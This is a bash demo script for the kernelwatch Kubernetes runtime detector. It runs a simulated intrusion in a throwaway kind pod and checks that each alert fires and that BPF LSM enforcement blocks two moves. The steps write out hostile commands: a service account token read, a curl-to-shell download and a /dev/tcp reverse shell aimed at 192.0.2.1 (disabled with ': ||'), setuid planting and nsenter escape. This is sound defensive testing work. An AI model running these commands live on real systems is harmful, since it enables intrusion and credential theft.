#!/usr/bin/env bash
# One-command kind demo: installs kernelwatch and runs a harmless, simulated
# intrusion inside a throwaway pod, checking that each step raises its alert.
set -euo pipefail

CLUSTER=kernelwatch-demo
CTX="kind-$CLUSTER"
NS=kernelwatch
IMAGE=kernelwatch:demo
APP_IMAGE=curlimages/curl:8.11.1
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ROOT="$(cd "$DIR/../.." && pwd)"

UI_PORT=9091
NO_WAIT=false
KEEP=false
CLEANUP=false
PREBUILT=""
KEPT="${XDG_CACHE_HOME:-$HOME/.cache}/kernelwatch-demo.kubeconfig"
DOCKER=(docker)
KIND=(kind)
PF_PID=""
WORK=""
CREATED=false

if [ -t 1 ] && [ -z "${NO_COLOR:-}" ]; then
  B=$'\033[1m' A=$'\033[33m' G=$'\033[32m' R=$'\033[31m' D=$'\033[2m' Z=$'\033[0m'
else
  B="" A="" G="" R="" D="" Z=""
fi
log() { printf '%s==>%s %s\n' "$A" "$Z" "$*"; }
ok() { printf '  %s✔%s %s\n' "$G" "$Z" "$*"; }
bad() { printf '  %s✘%s %s\n' "$R" "$Z" "$*"; }
note() { printf '    %s%s%s\n' "$D" "$*" "$Z"; }
die() { printf '%serror:%s %s\n' "$R" "$Z" "$*" >&2; exit 1; }

usage() {
  cat <<EOF
kernelwatch kind demo

Usage: examples/kind-demo/run.sh [options]

  --no-wait        Exit after the summary instead of serving the dashboard until Ctrl-C
  --keep           Leave the cluster running on exit
  --cleanup        Delete the $CLUSTER cluster and exit
  --ui-port PORT   Local port for the dashboard (default 9091)
  --image REF      Use an already built local image instead of building one
  -h, --help       Show this help

Needs docker, kind, kubectl, helm and curl on a Linux host with cgroup v2 and BTF.
EOF
}

while [ $# -gt 0 ]; do
  case "$1" in
    --no-wait) NO_WAIT=true ;;
    --keep) KEEP=true ;;
    --cleanup) CLEANUP=true ;;
    --ui-port) [ $# -ge 2 ] || die "--ui-port needs a value"; UI_PORT=$2; shift ;;
    --ui-port=*) UI_PORT=${1#*=} ;;
    --image) [ $# -ge 2 ] || die "--image needs a value"; PREBUILT=$2; shift ;;
    -h | --help) usage; exit 0 ;;
    *) usage >&2; die "unknown argument: $1" ;;
  esac
  shift
done
if ! [[ $UI_PORT =~ ^[0-9]{1,5}$ ]] || [ "$((10#$UI_PORT))" -lt 1 ] || [ "$((10#$UI_PORT))" -gt 65535 ]; then
  die "invalid port: $UI_PORT"
fi

missing=0
need() {
  command -v "$1" >/dev/null 2>&1 && return
  printf 'missing %s: %s\n' "$1" "$2" >&2
  missing=1
}
need docker "https://docs.docker.com/get-docker/"
need kind "https://kind.sigs.k8s.io/docs/user/quick-start/#installation"
if [ "$CLEANUP" = false ]; then
  need kubectl "https://kubernetes.io/docs/tasks/tools/"
  need helm "https://helm.sh/docs/intro/install/"
  need curl "install curl with your package manager"
fi
[ "$missing" = 0 ] || exit 1

if ! docker info >/dev/null 2>&1; then
  if command -v sudo >/dev/null 2>&1 && sudo -n docker info >/dev/null 2>&1; then
    DOCKER=(sudo -n docker)
    KIND=(sudo -n env "PATH=$PATH" kind)
  else
    die "cannot reach the Docker daemon; start Docker or check your permissions"
  fi
fi

cluster_exists() { "${KIND[@]}" get clusters 2>/dev/null | grep -qx "$CLUSTER"; }
delete_cluster() { "${KIND[@]}" delete cluster --name "$CLUSTER" >/dev/null 2>&1; }

if [ "$CLEANUP" = true ]; then
  log "Deleting cluster $CLUSTER"
  delete_cluster
  rm -f "$KEPT"
  exit 0
fi

kc() { kubectl --context "$CTX" "$@"; }

finish() {
  local status=$?
  trap - EXIT INT TERM
  if [ -n "$PF_PID" ]; then kill "$PF_PID" 2>/dev/null || true; fi
  if [ "$CREATED" = true ]; then
    if [ "$status" -ne 0 ] && [ "$status" -ne 130 ]; then
      kc -n "$NS" get pods >&2 2>/dev/null || true
      kc -n "$NS" logs daemonset/kernelwatch --tail=20 >&2 2>/dev/null || true
    fi
    if [ "$KEEP" = true ]; then
      mkdir -p "$(dirname "$KEPT")"
      install -m 600 "$KUBECONFIG" "$KEPT"
      log "Cluster $CLUSTER kept. Its kubeconfig is $KEPT"
      note "Remove it with: examples/kind-demo/run.sh --cleanup"
    else
      log "Deleting cluster $CLUSTER"
      delete_cluster || true
    fi
  fi
  [ -z "$WORK" ] || rm -rf "$WORK"
  exit "$status"
}
trap finish EXIT
trap 'exit 130' INT TERM

WORK=$(mktemp -d)
export KUBECONFIG="$WORK/kubeconfig"

if [ -n "$PREBUILT" ]; then
  "${DOCKER[@]}" tag "$PREBUILT" "$IMAGE" || die "image $PREBUILT not found locally"
else
  log "Building $IMAGE (the first build takes several minutes)"
  # --load matters when the default builder uses the docker-container driver.
  if ! "${DOCKER[@]}" build --load -t "$IMAGE" "$ROOT" >"$WORK/build.log" 2>&1; then
    tail -30 "$WORK/build.log" >&2
    die "image build failed"
  fi
fi

if cluster_exists; then
  log "Reusing cluster $CLUSTER"
else
  log "Creating cluster $CLUSTER"
  CREATED=true
  "${KIND[@]}" create cluster --name "$CLUSTER" --wait 180s >"$WORK/kind.log" 2>&1 || { cat "$WORK/kind.log" >&2; die "could not create the cluster"; }
fi
CREATED=true
"${KIND[@]}" get kubeconfig --name "$CLUSTER" >"$KUBECONFIG"

log "Loading images into the cluster"
# Pull on the host so the node needs no registry access.
"${DOCKER[@]}" image inspect "$APP_IMAGE" >/dev/null 2>&1 || "${DOCKER[@]}" pull -q "$APP_IMAGE" >/dev/null
for img in "$IMAGE" "$APP_IMAGE"; do
  if ! "${KIND[@]}" load docker-image "$img" --name "$CLUSTER" >/dev/null 2>&1; then
    # Docker's containerd store omits other platforms' layers, which breaks kind load.
    "${DOCKER[@]}" save "$img" >"$WORK/img.tar"
    for node in $("${KIND[@]}" get nodes --name "$CLUSTER"); do
      "${DOCKER[@]}" exec -i "$node" ctr --namespace=k8s.io images import --digests - <"$WORK/img.tar" >/dev/null
    done
  fi
done

log "Deploying the storefront app"
kc delete namespace shop --ignore-not-found --wait=true >/dev/null
kc apply -f "$DIR/victim.yaml" >/dev/null
kc -n shop rollout status deployment/storefront --timeout=120s >/dev/null
VICTIM=$(kc -n shop get pods -l app=storefront -o jsonpath='{.items[0].metadata.name}')
vx() { kc -n shop exec "$VICTIM" -- "$@"; }

# Hosts without xt_statistic cannot run kube-proxy in iptables mode.
reachable() { vx curl -sk -o /dev/null -m 5 https://kubernetes.default.svc/livez >/dev/null 2>&1; }
if ! reachable; then
  log "ClusterIP unreachable; switching kube-proxy to nftables mode"
  kc -n kube-system get configmap kube-proxy -o json | sed 's/mode: iptables/mode: nftables/' | kc replace -f - >/dev/null
  kc -n kube-system rollout restart daemonset/kube-proxy >/dev/null
  kc -n kube-system rollout status daemonset/kube-proxy --timeout=120s >/dev/null
  up=false
  for _ in $(seq 1 30); do
    if reachable; then up=true; break; fi
    sleep 2
  done
  [ "$up" = true ] || die "ClusterIP services are still unreachable"
fi

ENFORCE=false
VALUES=()
if grep -qw bpf /sys/kernel/security/lsm 2>/dev/null; then
  ENFORCE=true
  VALUES=(-f "$DIR/enforce-values.yaml")
  kc delete namespace vault --ignore-not-found --wait=true >/dev/null
  kc apply -f "$DIR/vault.yaml" >/dev/null
  kc -n vault rollout status deployment/ledger --timeout=120s >/dev/null
fi

log "Installing kernelwatch"
helm --kube-context "$CTX" upgrade --install kernelwatch "$ROOT/deploy/helm/kernelwatch" \
  --namespace "$NS" --create-namespace \
  --set image.repository="${IMAGE%:*}" --set image.tag="${IMAGE##*:}" \
  "${VALUES[@]}" --set-string podAnnotations.demo-run="$RANDOM" >/dev/null
# helm --wait can return before the DaemonSet has created its pod.
for _ in $(seq 1 30); do
  [ -n "$(kc -n "$NS" get pods -l app.kubernetes.io/name=kernelwatch -o name)" ] && break
  sleep 1
done
kc -n "$NS" rollout status daemonset/kernelwatch --timeout=180s >/dev/null
ok "kernelwatch is watching the node"

NODE_IP=$(kc get nodes -o jsonpath='{.items[0].status.addresses[?(@.type=="InternalIP")].address}')

field() { sed -n "s/.*\"$1\":\"\([^\"]*\)\".*/\1/p" <<<"$2"; }
find_alert() {
  kc -n "$NS" logs daemonset/kernelwatch 2>/dev/null | grep -F "\"rule_id\":\"$1\"" | grep -F "\"pod\":\"$VICTIM\"" | tail -n 1 || true
}

ROWS=()
FAILED=0
STEP=0
step() {
  local title=$1 rule=$2 story=$3
  shift 3
  STEP=$((STEP + 1))
  printf '\n%s[%d/10] %s%s\n' "$B" "$STEP" "$title" "$Z"
  note "$story"
  note "\$ $*"
  # Several of these commands are expected to fail; the attempt is what counts.
  vx "$@" >/dev/null 2>&1 || true
  local alert=""
  for _ in $(seq 1 20); do
    alert=$(find_alert "$rule")
    [ -n "$alert" ] && break
    sleep 0.5
  done
  if [ -n "$alert" ]; then
    local sev comm mitre
    sev=$(field severity "$alert")
    comm=$(field comm "$alert")
    mitre=$(sed -n 's/.*"mitre":\[\([^]]*\)\].*/\1/p' <<<"$alert" | tr -d '"')
    ok "$rule  [$sev]  $mitre"
    note "$(field description "$alert") (process: $comm, pod: $VICTIM)"
    ROWS+=("$(printf '%-30s %-9s %-17s %s' "$rule" "$sev" "$mitre" "fired")")
  else
    bad "$rule did not fire"
    FAILED=$((FAILED + 1))
    ROWS+=("$(printf '%-30s %-9s %-17s %s' "$rule" "-" "-" "MISSING")")
  fi
}

printf '\n%sA simulated intrusion into %s%s\n' "$A" "$VICTIM" "$Z"
step "Foothold" shell-in-container "An intruder gets a shell inside the container." \
  sh -c 'id; sleep 0.1'
step "Credential theft" service-account-token-read "They read the pod's service account token." \
  cat /var/run/secrets/kubernetes.io/serviceaccount/token
step "Cluster discovery" api-server-access-from-pod "They probe the Kubernetes API server." \
  curl -sk -m 3 -o /dev/null "https://$NODE_IP:6443/version"
step "Tooling" package-manager-in-container "They try to install more tools." \
  apk --version
step "Tampering" write-below-etc "They write a file under /etc." \
  cp /etc/hostname /etc/storefront/implant
step "Cryptomining" crypto-mining-port "They reach for a mining pool port (aimed at the local node here)." \
  curl -s -m 2 -o /dev/null "http://$NODE_IP:3333/"
step "Payload download" download-pipe-to-shell "They pipe a script from the internet into a shell (disabled here)." \
  sh -c ': || curl -s http://192.0.2.1/install.sh | sh'
step "Command and control" reverse-shell "They open a reverse shell to their server (disabled here)." \
  sh -c ': || bash -i >& /dev/tcp/192.0.2.1/9001 0>&1'
step "Persistence" chmod-setuid "They try to plant a setuid binary." \
  chmod u+s /etc/storefront/implant
step "Escape attempt" namespace-escape-tool "They try to enter the host's namespaces, which this pod is not allowed to do." \
  nsenter -t 1 -m true

printf '\n%sSummary%s\n' "$B" "$Z"
printf '  %-30s %-9s %-17s %s\n' RULE SEVERITY "ATT&CK" RESULT
printf '  %s\n' "${ROWS[@]}"
printf '\n%d of %d expected alerts fired in %ds.\n' "$((STEP - FAILED))" "$STEP" "$SECONDS"
[ "$FAILED" = 0 ] || exit 1

if [ "$ENFORCE" = true ]; then
  VAULT=$(kc -n vault get pods -l app=ledger -o jsonpath='{.items[0].metadata.name}')
  bx() { kc -n vault exec "$VAULT" -- "$@"; }
  kc -n "$NS" logs daemonset/kernelwatch >"$WORK/agent.log"
  grep -q "BPF LSM enforcement enabled" "$WORK/agent.log" || die "enforcement did not start"
  printf '\n%sThe same moves against %s, where enforcement is on%s\n' "$A" "$VAULT" "$Z"
  bx ln -s /var/run/secrets/kubernetes.io/serviceaccount/token /tmp/notes
  blocked_alert() {
    kc -n "$NS" logs daemonset/kernelwatch 2>/dev/null | grep -F "\"rule_id\":\"$1\"" | grep -F '"blocked":true' | tail -n 1 || true
  }
  guard() {
    local title=$1 rule=$2 story=$3 alert="" out=""
    shift 3
    printf '\n%s%s%s\n' "$B" "$title" "$Z"
    note "$story"
    note "\$ $*"
    # A new container comes into scope shortly after it starts, so allow a few tries.
    for _ in $(seq 1 10); do
      bx "$@" >/dev/null 2>"$WORK/err" || true
      out=$(head -n 1 "$WORK/err")
      sleep 0.5
      alert=$(blocked_alert "$rule")
      [ -n "$alert" ] && break
    done
    [ -n "$alert" ] || die "$rule did not block"
    [ -z "$out" ] || note "$out"
    ok "$rule  BLOCKED"
    note "$(field description "$alert") (pod: $VAULT)"
  }
  guard "Credential theft, denied" demo-block-token "They hide the token behind a symlink. The kernel checks the real path." \
    cat /tmp/notes
  guard "Cryptomining, denied" demo-block-mining "They reach for the mining pool port again." \
    curl -sS -m 2 -o /dev/null "http://$NODE_IP:3333/"
  printf '\n2 of 2 attempts were blocked.\n'
else
  [ -z "${KERNELWATCH_REQUIRE_LSM:-}" ] || die "BPF LSM required"
  printf '\n'
  note "Skipping the enforcement part: this kernel has no active BPF LSM."
fi

kubectl --context "$CTX" -n "$NS" port-forward daemonset/kernelwatch "$UI_PORT:9091" >"$WORK/pf.log" 2>&1 &
PF_PID=$!
for _ in $(seq 1 20); do
  curl -sf -o /dev/null "http://127.0.0.1:$UI_PORT/api/stats" && break
  kill -0 "$PF_PID" 2>/dev/null || break
  sleep 0.5
done
curl -sf -o /dev/null "http://127.0.0.1:$UI_PORT/api/stats" || { cat "$WORK/pf.log" >&2; die "could not forward the dashboard; try another --ui-port"; }

printf '\n'
log "Dashboard: http://127.0.0.1:$UI_PORT"
note "Terminal UI: kernelwatch tui --connect 127.0.0.1:$UI_PORT"
if [ "$NO_WAIT" = true ]; then
  if [ "$KEEP" = true ]; then
    note "Reopen it with: kubectl --kubeconfig $KEPT -n $NS port-forward daemonset/kernelwatch $UI_PORT:9091"
  fi
  exit 0
fi
log "Press Ctrl-C to finish"
wait "$PF_PID" || true
